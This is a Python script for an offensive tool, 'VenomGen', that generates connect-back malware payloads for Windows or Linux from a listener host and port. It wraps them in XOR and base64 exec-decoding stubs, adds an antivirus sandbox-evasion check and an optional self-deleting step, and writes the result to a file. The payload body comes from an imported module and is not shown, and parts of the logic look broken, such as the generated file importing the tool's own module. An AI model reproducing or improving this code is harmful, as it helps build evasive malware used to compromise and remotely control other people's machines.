import argparse
from core.encoder import xor_encrypt, base64_encode
from core.payloads import get_payload
from core.av_bypass import sandbox_check
import os

def build_payload(lhost, lport, os_type, encoders, self_destruct):
    raw_payload = get_payload(lhost, lport, os_type)
    
    if 'xor' in encoders:
        raw_payload = xor_encrypt(raw_payload, 23)
    
    if 'base64' in encoders:
        raw_payload = base64_encode(raw_payload)
        decode_stub = "import base64\nexec(base64.b64decode(\"{}\"))".format(raw_payload)
    else:
        decode_stub = raw_payload

    final_payload = f"import os\n"
    final_payload += f"from core.av_bypass import sandbox_check\n"
    final_payload += f"if not sandbox_check(): exit()\n"
    final_payload += decode_stub + "\n"

    if self_destruct:
        final_payload += "try: os.remove(__file__)\nexcept: pass\n"
    
    return final_payload

def main():
    parser = argparse.ArgumentParser(description="💀 VenomGen - Advanced Payload Generator")
    parser.add_argument("--lhost", required=True)
    parser.add_argument("--lport", required=True, type=int)
    parser.add_argument("--os", required=True, choices=["windows", "linux"])
    parser.add_argument("--encode", default="", help="comma-separated (xor, base64)")
    parser.add_argument("--self-destruct", action="store_true")
    parser.add_argument("--output", default="payload.py")

    args = parser.parse_args()
    encoders = args.encode.split(",") if args.encode else []
    payload = build_payload(args.lhost, args.lport, args.os, encoders, args.self_destruct)

    with open(args.output, "w") as f:
        f.write(payload)
    print(f"[+] Payload saved as {args.output}")

if __name__ == "__main__":
    main()
